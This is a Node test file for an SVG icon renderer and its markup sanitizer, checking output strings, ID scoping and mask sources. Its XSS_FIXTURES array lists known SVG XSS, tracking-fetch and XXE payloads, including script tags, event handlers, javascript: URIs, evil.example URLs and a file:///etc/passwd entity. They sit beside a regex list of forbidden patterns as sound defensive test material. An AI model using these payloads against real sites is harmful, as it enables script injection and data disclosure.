import assert from "node:assert/strict";
import test from "node:test";

import * as icon from "../src/core/icon.ts";
import * as core from "../src/core/index.ts";

const {
  GLASS_ICON_MAX_SVG_BYTES,
  createGlassIconElement,
  isGlassIconDescriptor,
  isSafeGlassIconMaskSrc,
  renderGlassIconToString,
  resolveGlassIconSlot,
  sanitizeSvgMarkup,
} = icon;

// ---- A tiny DOM, just enough for createGlassIconElement, with an outerHTML that serialises like
// renderGlassIconToString (attributes in insertion order, `style` from setProperty calls).
function fakeDocument() {
  class Node {
    constructor(name, ns) {
      this.localName = name;
      this.namespaceURI = ns;
      this.attrs = [];
      this.children = [];
      const styles = [];
      this.style = { setProperty: (p, v) => styles.push(`${p}:${v}`) };
      this.styleText = () => styles.join(";");
    }
    setAttribute(n, v) {
      const i = this.attrs.findIndex(([k]) => k === n);
      if (i >= 0) this.attrs[i] = [n, String(v)];
      else this.attrs.push([n, String(v)]);
    }
    setAttributeNS(_ns, n, v) {
      this.setAttribute(n, v);
    }
    appendChild(c) {
      this.children.push(c);
      return c;
    }
    get outerHTML() {
      const esc = (s) => s.replace(/&/g, "&amp;").replace(/"/g, "&quot;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
      const attrs = [...this.attrs];
      if (this.styleText()) attrs.push(["style", this.styleText()]);
      const a = attrs.map(([k, v]) => ` ${k}="${esc(v)}"`).join("");
      const inner = this.children.map((c) => (typeof c.text === "string" ? esc(c.text) : c.outerHTML)).join("");
      return `<${this.localName}${a}>${inner}</${this.localName}>`;
    }
  }
  return {
    createElementNS: (ns, name) => new Node(name, ns),
    createElement: (name) => new Node(name, "http://www.w3.org/1999/xhtml"),
    createTextNode: (text) => ({ text }),
  };
}

const GRADIENT_ICON = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24">
  <defs>
    <linearGradient id="g" x1="0" y1="0" x2="1" y2="1"><stop offset="0" stop-color="#f00"/><stop offset="1" stop-color="#00f"/></linearGradient>
    <clipPath id="c"><circle cx="12" cy="12" r="10"/></clipPath>
  </defs>
  <rect width="24" height="24" fill="url(#g)" clip-path="url(#c)"/>
  <path d="M4 4h16" stroke="url('#g')" mask="url(#outside)"/>
</svg>`;

// Known SVG XSS / exfiltration payloads. None of them may survive as executable or fetching markup.
const XSS_FIXTURES = [
  `<svg onload="alert(1)"><path d="M0 0"/></svg>`,
  `<svg><script>alert(1)</script><path d="M0 0"/></svg>`,
  `<svg><script xlink:href="data:,alert(1)"/></svg>`,
  `<svg><foreignObject><iframe src="javascript:alert(1)"></iframe></foreignObject></svg>`,
  `<svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>`,
  `<svg><a href="javascript:alert(1)"><rect width="9" height="9"/></a></svg>`,
  `<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>`,
  `<svg><image href="https://evil.example/track.png"/></svg>`,
  `<svg><image xlink:href="javascript:alert(1)"/></svg>`,
  `<svg><use href="https://evil.example/sprite.svg#a"/></svg>`,
  `<svg><use xlink:href="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+"/></svg>`,
  `<svg><style>@import url(https://evil.example/x.css); rect{fill:url(https://evil.example/f)}</style></svg>`,
  `<svg><rect style="fill:url(https://evil.example/f)" width="9" height="9"/></svg>`,
  `<svg><rect fill="url(https://evil.example/f#x)" width="9" height="9"/></svg>`,
  `<svg><linearGradient id="a" href="https://evil.example/g.svg#b"/></svg>`,
  `<svg><animate attributeName="href" to="javascript:alert(1)"/><set attributeName="onmouseover" to="alert(1)"/></svg>`,
  `<svg><path d="M0 0" ONLOAD="alert(1)" OnClick="alert(1)"/></svg>`,
  `<svg><path d="M0 0" onload&#x3D;"alert(1)"/></svg>`,
  `<svg><g><g><g><script>alert(1)</script></g></g></g></svg>`,
  `<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/passwd">]><svg><title>&x;</title></svg>`,
  `<?xml-stylesheet href="https://evil.example/x.xsl"?><svg/>`,
  `<svg><![CDATA[<script>alert(1)</script>]]></svg>`,
  `<svg><!--<script>alert(1)</script>--><path d="M0 0"/></svg>`,
  `<svg><title><script>alert(1)</script></title></svg>`,
  `<svg><title>"><img src=x onerror=alert(1)></title></svg>`,
  `<svg><linearGradient id="g" href="&#106;avascript:alert(1)"/></svg>`,
  `<svg><path d="M0 0" fill="javascript:alert(1)"/></svg>`,
  `<svg><discard onbegin="alert(1)"/><handler>alert(1)</handler></svg>`,
  `<svg/onload=alert(1)>`,
  `<svg><iframe srcdoc="<script>alert(1)</script>"></iframe></svg>`,
  `<img src=x onerror=alert(1)>`,
  `<svg><circle r="5" clip-path="url(&quot;https://evil.example/c#x&quot;)"/></svg>`,
];

const FORBIDDEN = [
  /<script/i,
  /<style/i,
  /<foreignObject/i,
  /<image/i,
  /<use/i,
  /<iframe/i,
  /<img/i,
  /<a[\s>]/i,
  /<animate/i,
  /<set/i,
  /<discard/i,
  /<handler/i,
  /<!/,
  /<\?/,
  /\son\w+\s*=/i,
  /javascript:/i,
  /https?:/i,
  /data:/i,
  /\sstyle=/i,
  /file:/i,
];

test("path descriptors render as currentColor SVG with the site's stroke defaults", () => {
  const out = renderGlassIconToString({ kind: "path", d: "M3 12h18" });
  assert.equal(
    out,
    '<svg class="lgw-icon" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.9" stroke-linecap="round" stroke-linejoin="round" data-lgw-icon-stroke="" aria-hidden="true" focusable="false"><path d="M3 12h18"></path></svg>',
  );
  const filled = renderGlassIconToString(
    { kind: "path", d: ["M2 2h4v4z", "M10 10h4v4z"], mode: "fill", viewBox: "0 0 16 16" },
    { size: 17 },
  );
  assert.equal(
    filled,
    '<svg class="lgw-icon" viewBox="0 0 16 16" fill="currentColor" width="17" height="17" aria-hidden="true" focusable="false"><path d="M2 2h4v4z"></path><path d="M10 10h4v4z"></path></svg>',
  );
  // An explicit stroke width is the descriptor's own, so the --lgw-icon-stroke marker is left off.
  assert.match(renderGlassIconToString({ kind: "path", d: "M0 0", strokeWidth: 1.5 }), /stroke-width="1.5"/);
  assert.doesNotMatch(renderGlassIconToString({ kind: "path", d: "M0 0", strokeWidth: 1.5 }), /data-lgw-icon-stroke/);
});

test("path data and viewBox that aren't numbers and commands never reach the markup", () => {
  const out = renderGlassIconToString({ kind: "path", d: ['M0 0"/><script>alert(1)</script>', "M1 1h2"], viewBox: '0 0 24 24" onload="x' });
  assert.doesNotMatch(out, /script|onload/);
  assert.match(out, /viewBox="0 0 24 24"/);
  assert.match(out, /<path d="M1 1h2"><\/path>/);
  assert.equal((out.match(/<path/g) ?? []).length, 1);
});

test("sanitizeSvgMarkup removes every known SVG XSS and fetch payload", () => {
  for (const payload of XSS_FIXTURES) {
    const out = sanitizeSvgMarkup(payload);
    for (const bad of FORBIDDEN) assert.doesNotMatch(out, bad, `${payload}\n  → ${out}`);
    assert.equal(sanitizeSvgMarkup(out), out, `sanitising is idempotent for ${payload}`);
  }
});

test("sanitizeSvgMarkup keeps real icon structure: gradients, clip paths, masks, local refs", () => {
  const out = sanitizeSvgMarkup(GRADIENT_ICON);
  for (const keep of [
    'xmlns="http://www.w3.org/2000/svg"',
    'viewBox="0 0 24 24"',
    "<linearGradient",
    '<stop offset="0" stop-color="#f00"></stop>',
    '<clipPath id="c">',
    'fill="url(#g)"',
    'clip-path="url(#c)"',
    'stroke="url(\'#g\')"',
  ]) {
    assert.ok(out.includes(keep), `keeps ${keep}\n  → ${out}`);
  }
  // Text survives only inside <title>, escaped.
  assert.equal(
    sanitizeSvgMarkup("<svg><title>a &lt;b&gt; &amp; c</title>stray<path d='M0 0'/></svg>"),
    '<svg><title>a &lt;b&gt; &amp; c</title><path d="M0 0"></path></svg>',
  );
  // Uppercase and odd casing normalise to SVG's names.
  assert.equal(sanitizeSvgMarkup('<SVG VIEWBOX="0 0 2 2"><LINEARGRADIENT ID="x"/></SVG>'), '<svg viewBox="0 0 2 2"><linearGradient id="x"></linearGradient></svg>');
  // The multicolour opt-out survives; other data attributes don't.
  assert.match(sanitizeSvgMarkup('<svg data-lgw-icon-tone="preserve" data-x="1"/>'), /^<svg data-lgw-icon-tone="preserve"><\/svg>$/);
});

test("markup that isn't an SVG, or is over 64 KB, sanitises to nothing", () => {
  assert.equal(GLASS_ICON_MAX_SVG_BYTES, 64 * 1024);
  assert.equal(sanitizeSvgMarkup(""), "");
  assert.equal(sanitizeSvgMarkup("<div><path d='M0 0'/></div>"), "");
  assert.equal(sanitizeSvgMarkup("just text"), "");
  const big = `<svg><path d="${"M0 0 ".repeat(14000)}"/></svg>`;
  assert.ok(new TextEncoder().encode(big).length > GLASS_ICON_MAX_SVG_BYTES);
  assert.equal(sanitizeSvgMarkup(big), "");
  assert.equal(renderGlassIconToString({ kind: "svg", svg: big }), "");
});

test("ids are scoped per render, with every local reference rewritten and outside refs left alone", () => {
  const base = renderGlassIconToString({ kind: "svg", svg: GRADIENT_ICON }, { idScope: "lgw-t0" });
  const ghost = renderGlassIconToString({ kind: "svg", svg: GRADIENT_ICON }, { idScope: "lgw-t0-ghost" });
  const ids = (s) => [...s.matchAll(/\sid="([^"]+)"/g)].map((m) => m[1]);
  assert.deepEqual(ids(base), ["lgw-t0-g", "lgw-t0-c"]);
  assert.deepEqual(ids(ghost), ["lgw-t0-ghost-g", "lgw-t0-ghost-c"]);
  assert.match(base, /fill="url\(#lgw-t0-g\)"/);
  assert.match(base, /clip-path="url\(#lgw-t0-c\)"/);
  assert.match(base, /stroke="url\('#lgw-t0-g'\)"/);
  assert.match(base, /mask="url\(#outside\)"/, "a reference to an id this icon doesn't define is left alone");
  // Characters React's useId() emits (":", "«", "»") are folded so url(#…) stays valid.
  const odd = renderGlassIconToString({ kind: "svg", svg: GRADIENT_ICON }, { idScope: "«r1»:x" });
  assert.match(odd, /id="_r1__x-g"/);
  assert.match(odd, /url\(#_r1__x-g\)/);
  // Without a scope, ids are kept as written.
  assert.match(renderGlassIconToString({ kind: "svg", svg: GRADIENT_ICON }), /id="g"/);
});

test("svg descriptors get the icon root attributes, and a viewBox from width/height when they lack one", () => {
  const out = renderGlassIconToString({ kind: "svg", svg: '<svg width="16" height="16" onload="x"><path d="M0 0h16"/></svg>' }, { size: 20 });
  assert.equal(
    out,
    '<svg viewBox="0 0 16 16" fill="currentColor" class="lgw-icon" width="20" height="20" aria-hidden="true" focusable="false"><path d="M0 0h16"></path></svg>',
  );
  // An svg's default fill is black, which vanishes on dark glass, so a root without `fill` follows
  // the text colour (and with it the adaptive contrast flip). Its own fill, or the multicolour
  // opt-out, is kept as written.
  assert.match(renderGlassIconToString({ kind: "svg", svg: '<svg fill="none" stroke="currentColor"/>' }), /^<svg fill="none" stroke="currentColor" class="lgw-icon"/);
  assert.match(renderGlassIconToString({ kind: "svg", svg: '<svg data-lgw-icon-tone="preserve"/>' }), /^<svg data-lgw-icon-tone="preserve" class="lgw-icon"/);
});

test("mask descriptors paint an alpha mask (W1) with both prefixed and standard properties (W2)", () => {
  const out = renderGlassIconToString({ kind: "mask", src: "data:image/png;base64,AAAA" }, { size: 20 });
  assert.match(out, /^<span class="lgw-icon lgw-icon--mask" aria-hidden="true" style="[^"]+"><\/span>$/);
  for (const part of [
    "-webkit-mask:url(&quot;data:image/png;base64,AAAA&quot;) center / contain no-repeat",
    "mask:url(&quot;data:image/png;base64,AAAA&quot;) center / contain no-repeat",
    "-webkit-mask-source-type:alpha",
    "mask-mode:alpha",
    "background-color:currentColor",
    "width:20px",
    "height:20px",
  ]) {
    assert.ok(out.includes(part), `has ${part}\n  → ${out}`);
  }
  assert.doesNotMatch(out, /luminance/);
  for (const src of ["javascript:alert(1)", "http://x/y.png", 'data:image/png;base64,A")', "data:text/html,<script>", "https://x/y z.png"]) {
    assert.equal(isSafeGlassIconMaskSrc(src), false, src);
    assert.equal(renderGlassIconToString({ kind: "mask", src }), "", src);
  }
  assert.equal(isSafeGlassIconMaskSrc("https://cdn.example/icon.svg"), true);
});

test("createGlassIconElement builds the same tree the string renderer emits", () => {
  const doc = fakeDocument();
  const cases = [
    [{ kind: "path", d: ["M3 12h18", "M12 3v18"] }, { size: 20 }],
    [{ kind: "svg", svg: GRADIENT_ICON }, { idScope: "s1" }],
    [{ kind: "svg", svg: "<svg><title>a &amp; b</title><path d='M0 0'/></svg>" }, {}],
    [{ kind: "mask", src: "https://cdn.example/icon.svg" }, { size: 17 }],
  ];
  for (const [desc, opts] of cases) {
    const el = createGlassIconElement(doc, desc, opts);
    assert.ok(el, JSON.stringify(desc));
    assert.equal(el.outerHTML.replace(/\s+xmlns(:xlink)?="[^"]*"/g, ""), renderGlassIconToString(desc, opts).replace(/\s+xmlns(:xlink)?="[^"]*"/g, ""));
  }
  assert.equal(createGlassIconElement(doc, { kind: "mask", src: "javascript:alert(1)" }), null);
  assert.equal(createGlassIconElement(doc, { kind: "svg", svg: "<div/>" }), null);
});

test("isGlassIconDescriptor tells descriptors from React nodes", () => {
  assert.equal(isGlassIconDescriptor({ kind: "path", d: "M0 0" }), true);
  assert.equal(isGlassIconDescriptor({ kind: "svg", svg: "<svg/>" }), true);
  assert.equal(isGlassIconDescriptor({ kind: "mask", src: "https://x/y.png" }), true);
  for (const notOne of [null, undefined, "M0 0", 3, [], [{ kind: "path", d: "M0 0" }], { kind: "path" }, { kind: "emoji" }, { $$typeof: Symbol.for("react.element"), kind: "path", d: "M0 0", props: {} }]) {
    assert.equal(isGlassIconDescriptor(notOne), false, String(notOne));
  }
  assert.deepEqual(resolveGlassIconSlot((s) => ({ kind: "path", d: s.active ? "M1 1" : "M0 0" }), { active: true }), { kind: "path", d: "M1 1" });
  assert.equal(resolveGlassIconSlot(() => null, { active: false }), null);
  assert.equal(resolveGlassIconSlot(undefined, { active: false }), null);
});

test("the icon API ships from ./core with no DOM touched at import", () => {
  for (const name of ["renderGlassIconToString", "createGlassIconElement", "sanitizeSvgMarkup", "isGlassIconDescriptor", "resolveGlassIconSlot", "isSafeGlassIconMaskSrc", "GLASS_ICON_MAX_SVG_BYTES"]) {
    assert.ok(name in core, `./core exports ${name}`);
  }
  assert.equal(typeof globalThis.document, "undefined", "this test runs without a DOM, so import didn't need one");
});
